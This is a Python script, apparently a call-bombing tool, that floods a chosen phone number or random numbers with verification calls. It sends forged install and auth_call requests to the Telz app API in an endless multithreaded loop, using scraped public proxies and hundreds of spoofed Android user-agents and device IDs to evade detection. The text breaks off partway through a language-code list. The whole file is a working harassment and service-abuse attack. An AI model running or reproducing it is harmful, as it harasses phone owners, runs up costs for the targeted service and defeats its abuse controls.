import subprocess
import sys
import random
import time
import uuid
import string
import json
import webbrowser
import os
import threading
from concurrent.futures import ThreadPoolExecutor


def install_libs():
  libs = ["requests", "termcolor", "pyfiglet", "streamlit"]
  for lib in libs:
    try:
      __import__(lib)
    except ImportError:
      print(f"[*] Installing {lib}...")
      subprocess.check_call([sys.executable, "-m", "pip", "install", lib])


install_libs()

import requests
from termcolor import colored
import pyfiglet
import streamlit as st


def generate_unique_ids():
  timestamp = int(time.time() * 1000)
  random_id = "".join(
      random.choices(string.ascii_lowercase + string.digits, k=16)
  )
  unique_uuid = uuid.uuid4()
  return timestamp, random_id, unique_uuid


def fetch_internal_proxies():
  internal_proxies = []
  sources = [
      (
          "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&timeout=10000&country=all",
          "socks4://",
      ),
      (
          "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=socks5&timeout=10000&country=all",
          "socks5://",
      ),
      (
          "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all",
          "http://",
      ),
      (
          "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
          "socks4://",
      ),
      (
          "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
          "http://",
      ),
      (
          "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
          "http://",
      ),
      (
          "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
          "socks4://",
      ),
  ]
  for url, prefix in sources:
    try:
      response = requests.get(url, timeout=6)
      if response.status_code == 200:
        for line in response.text.splitlines():
          clean = line.strip()
          if clean:
            if "://" in clean:
              internal_proxies.append(clean)
            else:
              internal_proxies.append(f"{prefix}{clean}")
    except:
      continue
  return list(set(internal_proxies))


def load_proxies(filename="gx1gx1.txt"):
  # سحب تلقائي بالكامل بدون الاعتماد على أي ملف
  return fetch_internal_proxies()


def get_random_proxy(proxies):
  if not proxies:
    return None
  proxy_addr = random.choice(proxies)
  return {"http": proxy_addr, "https": proxy_addr}


def get_proxy_info(proxy):
  if not proxy:
    return "Direct Shadow Link"
  addr = proxy.get("http", "Proxy Node")
  return f"NODE // {addr}"


def send_install_request(url, headers, payload, proxy=None, session=None):
  client = session or requests
  try:
    response = client.post(
        url, data=payload, headers=headers, proxies=proxy, timeout=3.5
    )
    return response.ok and "ok" in response.text
  except:
    return False


def send_auth_call_request(url, headers, payload, proxy=None, session=None):
  client = session or requests
  try:
    response = client.post(
        url, data=payload, headers=headers, proxies=proxy, timeout=3.5
    )
    return response.ok and "ok" in response.text
  except:
    return False


def get_country_code():
  code = input(
      colored(
          "🌍 Enter Country Code without + (e.g., 964): ", "cyan", attrs=["bold"]
      )
  )
  return f"+{code.strip()}"


stats = {
    "ok": 0,
    "error": 0,
    "last_ip": "SHADOW-AUTO",
    "last_target": "-",
    "pool_size": 0,
}
stats_lock = threading.Lock()


def worker_task(
    country_code, number, proxies_list, foreign_langs, mode, stop_event
):
  install_url = "https://api.telz.com/app/install"
  auth_call_url = "https://api.telz.com/app/auth_call"
  session = requests.Session()

  # قائمة User-Agents لجعل كل طلب يبدو من جهاز مختلف
  user_agents = [
      "Telz-Android/17.5.17 (Samsung SM-G991B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2101K6G; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 7; Android 14)",
      "Telz-Android/17.5.17 (OnePlus 9 Pro; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-S901B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 2201116SG; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 6a; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2211; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A525F; Android 12)",
      "Telz-Android/17.5.17 (Huawei VOG-L29; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX3363; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2109; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G973F; Android 11)",
      "Telz-Android/17.5.17 (OnePlus Nord 2; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi M2007J3SG; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 5; Android 14)",
      "Telz-Android/17.5.17 (Samsung SM-S918B; Android 14)",
      "Telz-Android/17.5.17 (Xiaomi 23127PN0CG; Android 14)",
      "Telz-Android/17.5.17 (Google Pixel 8 Pro; Android 14)",
      "Telz-Android/17.5.17 (OnePlus 11; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A546B; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2307; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3706; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2202; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G998B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi M2102J20SG; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 4a; Android 11)",
      "Telz-Android/17.5.17 (OnePlus 8T; Android 12)",
      "Telz-Android/17.5.17 (Huawei ELE-L29; Android 10)",
      "Telz-Android/17.5.17 (Sony XQ-BC52; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G990B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 22101320G; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 7a; Android 14)",
      "Telz-Android/17.5.17 (Samsung SM-A715F; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2173; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3085; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-S908B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2101K7BNY; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 6 Pro; Android 13)",
      "Telz-Android/17.5.17 (OnePlus 10 Pro; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G980F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 2107113SG; Android 12)",
      "Telz-Android/17.5.17 (Oppo CPH2207; Android 11)",
      "Telz-Android/17.5.17 (Vivo V2105; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A346B; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 4 XL; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2125-4; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-N986B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117TY; Android 12)",
      "Telz-Android/17.5.17 (OnePlus Nord CE 2; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-M526BR; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3311; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 3a; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G781B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2011K2G; Android 12)",
      "Telz-Android/17.5.17 (Oppo CPH2359; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2207; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-S911B; Android 14)",
      "Telz-Android/17.5.17 (Asus ZS673KS; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A528B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 2201123G; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 6; Android 12)",
      "Telz-Android/17.5.17 (OnePlus 9; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G960F; Android 10)",
      "Telz-Android/17.5.17 (Xiaomi Redmi Note 10; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2125; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX2170; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-N975F; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 7 Pro; Android 14)",
      "Telz-Android/17.5.17 (Sony XQ-AT51; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A146B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 2203129G; Android 12)",
      "Telz-Android/17.5.17 (Nokia G21; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G996B; Android 13)",
      "Telz-Android/17.5.17 (Motorola XT2235-2; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 21061119DG; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-S906B; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2371; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3561; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G985F; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201116PG; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel Fold; Android 13)",
      "Telz-Android/17.5.17 (OnePlus 7T; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A325F; Android 12)",
      "Telz-Android/17.5.17 (Vivo V2025; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-N981B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi M2101K9G; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel XL; Android 10)",
      "Telz-Android/17.5.17 (Motorola XT2143-1; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A226B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 22101316G; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2025; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX3241; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-S916B; Android 14)",
      "Telz-Android/17.5.17 (OnePlus Nord; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G970F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 21081111RG; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 2; Android 10)",
      "Telz-Android/17.5.17 (Asus ZS590KS; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A536B; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2437; Android 13)",
      "Telz-Android/17.5.17 (Realme RMX3301; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G975F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2103K19G; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 3; Android 11)",
      "Telz-Android/17.5.17 (OnePlus 8 Pro; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G950F; Android 9)",
      "Telz-Android/17.5.17 (Huawei CLT-L29; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A725F; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi M1901F7G; Android 10)",
      "Telz-Android/17.5.17 (Oppo CPH2273; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3511; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-S711B; Android 14)",
      "Telz-Android/17.5.17 (Vivo V2111; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A515F; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117SG; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 4; Android 12)",
      "Telz-Android/17.5.17 (OnePlus 9RT; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G955F; Android 9)",
      "Telz-Android/17.5.17 (Huawei POT-LX1; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A505F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2101K6P; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2001; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX2001; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-N960F; Android 10)",
      "Telz-Android/17.5.17 (Google Pixel 2 XL; Android 11)",
      "Telz-Android/17.5.17 (Sony XQ-AS52; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-M325FV; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2109119DG; Android 11)",
      "Telz-Android/17.5.17 (OnePlus Nord CE; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G770F; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2135-2; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A137F; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2197; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3393; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-S9110; Android 14)",
      "Telz-Android/17.5.17 (Xiaomi M2012K11AG; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 5a; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G981B; Android 12)",
      "Telz-Android/17.5.17 (OnePlus 10T; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A526B; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2027; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 2201116TG; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G930F; Android 8)",
      "Telz-Android/17.5.17 (Huawei LYA-L29; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-N950F; Android 9)",
      "Telz-Android/17.5.17 (Oppo CPH2363; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3081; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G920F; Android 7)",
      "Telz-Android/17.5.17 (Google Pixel 3 XL; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi Redmi Note 8; Android 10)",
      "Telz-Android/17.5.17 (OnePlus 6T; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A127F; Android 11)",
      "Telz-Android/17.5.17 (Motorola XT2041-3; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A217F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2004J19C; Android 10)",
      "Telz-Android/17.5.17 (Oppo CPH1907; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX2185; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-G986B; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 8; Android 14)",
      "Telz-Android/17.5.17 (Sony XQ-CQ52; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A236B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 21061110AG; Android 11)",
      "Telz-Android/17.5.17 (OnePlus 7 Pro; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-N985F; Android 12)",
      "Telz-Android/17.5.17 (Vivo V2108; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 2201117PG; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A336B; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel XL 2; Android 11)",
      "Telz-Android/17.5.17 (Huawei VNE-LX1; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-M127F; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2201; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3501; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-S901E; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2102J20SI; Android 12)",
      "Telz-Android/17.5.17 (OnePlus Nord CE 3; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G965F; Android 10)",
      "Telz-Android/17.5.17 (Motorola XT2153-1; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A037F; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 22011211G; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 7; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2477; Android 13)",
      "Telz-Android/17.5.17 (Realme RMX3370; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G991U; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2201; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A507F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 2201117SY; Android 12)",
      "Telz-Android/17.5.17 (OnePlus 8; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G977B; Android 12)",
      "Telz-Android/17.5.17 (Huawei MAR-LX1; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A705F; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 4a 5G; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2101K6I; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2145; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3191; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-N770F; Android 12)",
      "Telz-Android/17.5.17 (Asus ZS672KS; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A135F; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi Redmi Note 9; Android 10)",
      "Telz-Android/17.5.17 (OnePlus 11R; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G988B; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2128-1; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A047F; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2333; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3201; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-S918U; Android 14)",
      "Telz-Android/17.5.17 (Vivo V2024; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A525M; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117I; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 6; Android 14)",
      "Telz-Android/17.5.17 (OnePlus 9 Pro; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G935F; Android 8)",
      "Telz-Android/17.5.17 (Huawei FIG-LX1; Android 9)",
      "Telz-Android/17.5.17 (Samsung SM-A025F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2007J17G; Android 11)",
      "Telz-Android/17.5.17 (Oppo CPH2067; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX3521; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-N910F; Android 6)",
      "Telz-Android/17.5.17 (Google Pixel 5; Android 12)",
      "Telz-Android/17.5.17 (Sony XQ-CT54; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-M236B; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi 21091116UG; Android 11)",
      "Telz-Android/17.5.17 (OnePlus Nord N10; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G998U; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2101; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi 2201116SG; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A105F; Android 11)",
      "Telz-Android/17.5.17 (Google Pixel 3a XL; Android 11)",
      "Telz-Android/17.5.17 (Huawei VOG-L09; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-M515F; Android 12)",
      "Telz-Android/17.5.17 (Oppo CPH2269; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3630; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-S908U1; Android 13)",
      "Telz-Android/17.5.17 (Xiaomi M2101K6G; Android 13)",
      "Telz-Android/17.5.17 (OnePlus 7; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G973U; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2091-3; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A035F; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117TG; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 7; Android 14)",
      "Telz-Android/17.5.17 (Oppo CPH2343; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3360; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G991B; Android 12)",
      "Telz-Android/17.5.17 (Vivo V2023; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A515W; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201116PG; Android 12)",
      "Telz-Android/17.5.17 (OnePlus Nord 2T; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G981U; Android 13)",
      "Telz-Android/17.5.17 (Huawei ELE-L09; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A315F; Android 12)",
      "Telz-Android/17.5.17 (Google Pixel 2 XL; Android 10)",
      "Telz-Android/17.5.17 (Xiaomi Redmi 9; Android 10)",
      "Telz-Android/17.5.17 (Oppo CPH2135; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3471; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-N970F; Android 12)",
      "Telz-Android/17.5.17 (Asus ZS661KS; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A125F; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2006C3LG; Android 10)",
      "Telz-Android/17.5.17 (OnePlus 8 Pro; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G986U; Android 13)",
      "Telz-Android/17.5.17 (Motorola XT2167-2; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A145P; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2399; Android 12)",
      "Telz-Android/17.5.17 (Realme RMX3612; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-S901B; Android 14)",
      "Telz-Android/17.5.17 (Vivo V2203; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-A528B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117SG; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 6a; Android 14)",
      "Telz-Android/17.5.17 (OnePlus 9; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G960U; Android 10)",
      "Telz-Android/17.5.17 (Huawei POT-LX3; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A505G; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2101K6P; Android 12)",
      "Telz-Android/17.5.17 (Oppo CPH1931; Android 10)",
      "Telz-Android/17.5.17 (Realme RMX2027; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-N960U; Android 10)",
      "Telz-Android/17.5.17 (Google Pixel 3; Android 12)",
      "Telz-Android/17.5.17 (Sony XQ-AU52; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-M225FV; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2109119DG; Android 12)",
      "Telz-Android/17.5.17 (OnePlus Nord 3; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-G770U1; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2135-1; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-A042F; Android 13)",
      "Telz-Android/17.5.17 (Oppo CPH2219; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX3393; Android 13)",
      "Telz-Android/17.5.17 (Samsung SM-S911U; Android 14)",
      "Telz-Android/17.5.17 (Xiaomi M2012K11AG; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 5a; Android 14)",
      "Telz-Android/17.5.17 (Samsung SM-G981B; Android 13)",
      "Telz-Android/17.5.17 (OnePlus 10T; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A526U; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2027; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201116TG; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-G930U; Android 8)",
      "Telz-Android/17.5.17 (Huawei LYA-L09; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-N950U; Android 9)",
      "Telz-Android/17.5.17 (Oppo CPH2363; Android 13)",
      "Telz-Android/17.5.17 (Realme RMX3081; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G920U; Android 7)",
      "Telz-Android/17.5.17 (Google Pixel 3 XL; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi Redmi Note 8; Android 11)",
      "Telz-Android/17.5.17 (OnePlus 6T; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A127F; Android 12)",
      "Telz-Android/17.5.17 (Motorola XT2041-4; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-A217M; Android 11)",
      "Telz-Android/17.5.17 (Xiaomi M2004J19G; Android 10)",
      "Telz-Android/17.5.17 (Oppo CPH1907; Android 11)",
      "Telz-Android/17.5.17 (Realme RMX2185; Android 11)",
      "Telz-Android/17.5.17 (Samsung SM-G986B; Android 13)",
      "Telz-Android/17.5.17 (Google Pixel 8; Android 14)",
      "Telz-Android/17.5.17 (Sony XQ-CQ52; Android 14)",
      "Telz-Android/17.5.17 (Samsung SM-A236B; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 21061110AG; Android 12)",
      "Telz-Android/17.5.17 (OnePlus 7 Pro; Android 10)",
      "Telz-Android/17.5.17 (Samsung SM-N985F; Android 13)",
      "Telz-Android/17.5.17 (Vivo V2108; Android 12)",
      "Telz-Android/17.5.17 (Xiaomi 2201117PG; Android 12)",
      "Telz-Android/17.5.17 (Samsung SM-A336B; Android 12)",
  ]

  while not stop_event.is_set():
    target_number = number
    if mode == "2":
      target_number = "".join(random.choices(string.digits, k=10))
    elif mode == "3":
      target_number = "5" + "".join(random.choices(string.digits, k=8))

    foxx, fox, foxer = generate_unique_ids()
    random_android_version = str(random.randint(7, 14))
    random_lang = random.choice(foreign_langs)
    proxy = get_random_proxy(proxies_list)

    proxy_info = get_proxy_info(proxy) if proxy else "Direct Shadow Link"

    headers = {
        "User-Agent": random.choice(user_agents),
        "Content-Type": "application/json",
    }

    payload_install = json.dumps({
        "android_id": fox,
        "app_version": "17.5.17",
        "event": "install",
        "google_exists": "yes",
        "os": "android",
        "os_version": random_android_version,
        "play_market": True,
        "ts": foxx,
        "uuid": str(foxer),
    })

    ok_inc = 0
    err_inc = 0
    try:
      if send_install_request(
          install_url, headers, payload_install, proxy, session
      ):
        payload_auth_call = json.dumps({
            "android_id": fox,
            "app_version": "17.5.17",
            "attempt": "0",
            "event": "auth_call",
            "lang": random_lang,
            "os": "android",
            "os_version": random_android_version,
            "phone": f"{country_code}{target_number}",
            "ts": foxx,
            "uuid": str(foxer),
        })
        if send_auth_call_request(
            auth_call_url, headers, payload_auth_call, proxy, session
        ):
          ok_inc = 1
        else:
          err_inc = 1
      else:
        err_inc = 1
    except:
      err_inc = 1

    with stats_lock:
      stats["ok"] += ok_inc
      stats["error"] += err_inc
      stats["last_ip"] = proxy_info
      stats["last_target"] = f"{country_code}{target_number}"

    print(
        f"\r{colored('[+]', 'green')} Success: {stats['ok']} |"
        f" {colored('[-]', 'red')} Failed: {stats['error']} |"
        f" {colored('IP:', 'yellow')} {proxy_info}",
        end="",
    )


# القائمة الأصلية كاملة (بدون حذف حرف واحد)
foreign_langs = [
    "en",
    "fr",
    "de",
    "tr",
    "es",
    "pt",
    "it",
    "ko",
    "ru",
    "ja",
    "zh",
    "fa",
    "pl",
    "uk",
    "ar",
    "hi",
    "bn",
    "id",
    "ms",
    "vi",
    "th",
    "nl",
    "sv",
    "no",
    "da",
    "fi",
    "el",
    "cs",
    "hu",
    "ro",
    "sk",
    "sl",
    "sr",
    "hr",
    "lt",
    "lv",
    "et",
    "he",
    "ur",
    "ta",
    "te",
    "ml",
    "kn",
    "gu",
    "pa",
    "mr",
    "ne",
    "si",
    "my",
    "km",
    "lo",
    "am",
    "sw",
    "zu",
    "xh",
    "ig",
    "yo",
    "ha",
    "af",
    "eu",
    "gl",
    "ca",
    "is",
    "mk",
    "bs",
    "mt",
    "hy",
    "ka",
    "az",
    "kk",
    "uz",
    "mn",
    "tg",
    "tk",
    "ky",
    "ps",
    "ku",
    "ug",
    "sd",
    "lb",
    "sq",
    "be",
    "bg",
    "mo",
    "tt",
    "cv",
    "os",
    "fo",
    "sm",
    "fj",
    "to",
    "rw",
    "rn",
    "ny",
    "ss",
    "tn",
    "ts",
    "st",
    "ve",
    "wo",
    "ln",
    "kg",
    "ace",
    "ady",
    "ain",
    "akk",
    "als",
    "an",
    "ang",
    "arq",
    "arz",
    "ast",
    "av",
    "awa",
    "ay",
    "ba",
    "bal",
    "bar",
    "bcl",
    "ber",
    "bho",
    "bi",
    "bjn",
    "bm",
    "bo",
    "bpy",
    "br",
    "bsq",
    "bug",
    "bxr",
    "ceb",
    "ch",
    "cho",
    "chr",
    "chy",
    "ckb",
    "co",
    "cr",
    "crh",
    "csb",
    "cu",
    "cv",
    "cy",
    "dak",
    "dsb",
    "dv",
    "dz",
    "ee",
    "efi",
    "egy",
    "elx",
    "eml",
    "eo",
    "es-419",
    "et",
    "ext",
    "ff",
    "fit",
    "fj",
    "fo",
    "frp",
    "frr",
    "fur",
    "fy",
    "ga",
    "gaa",
    "gag",
    "gan",
    "gd",
    "gez",
    "glk",
    "gn",
    "gom",
    "got",
    "grc",
    "gsw",
    "gv",
    "hak",
    "haw",
    "hif",
    "ho",
    "hsb",
    "ht",
    "hz",
    "ia",
    "ie",
    "ik",
    "ilo",
    "inh",
    "io",
    "jam",
    "jbo",
    "jv",
    "kaa",
    "kab",
    "kbd",
    "kcg",
    "ki",
    "kj",
    "kl",
    "koi",
    "kr",
    "krl",
    "ksh",
    "kv",
    "kw",
    "la",
    "lad",
    "lam",
    "lb",
    "lez",
    "li",
    "lij",
    "lmo",
    "ln",
    "loz",
    "lrc",
    "ltg",
    "lv",
    "mad",
    "map",
    "mas",
    "mdf",
    "mg",
    "mh",
    "min",
    "mk",
    "ml",
    "mn",
    "mnc",
    "mni",
    "mos",
    "mrj",
    "ms",
    "mt",
    "mwl",
    "myv",
    "na",
    "nah",
    "nap",
    "nds",
    "ng",
    "niu",
    "nn",
    "no",
    "nov",
    "nrm",
    "nso",
    "nv",
    "ny",
    "nyn",
    "oc",
    "om",
    "or",
    "os",
    "pa",
    "pag",
    "pam",
    "pap",
    "pcd",
    "pdc",
    "pdt",
    "pfl",
    "pi",
    "pih",
    "pl",
    "pms",
    "pnb",
    "pnt",
    "prg",
    "qu",
    "qug",
    "raj",
    "rap",
    "rgn",
    "rif",
    "rm",
    "rmy",
    "rn",
    "roa",
    "rup",
    "rw",
    "sa",
